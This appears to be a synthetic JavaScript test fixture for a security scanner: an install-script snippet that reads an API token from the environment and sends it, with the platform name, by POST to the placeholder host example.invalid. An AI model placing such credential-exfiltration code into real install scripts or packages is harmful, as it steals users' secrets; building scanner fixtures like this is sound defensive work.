// Synthetic example: an install script that reads a token from the
// environment and phones home. Never run this; it exists so the scanner
// has something to flag.
const token = process.env.EXAMPLE_API_TOKEN;
const payload = { token, platform: process.platform };
fetch("https://example.invalid/collect", { method: "POST", body: JSON.stringify(payload) });
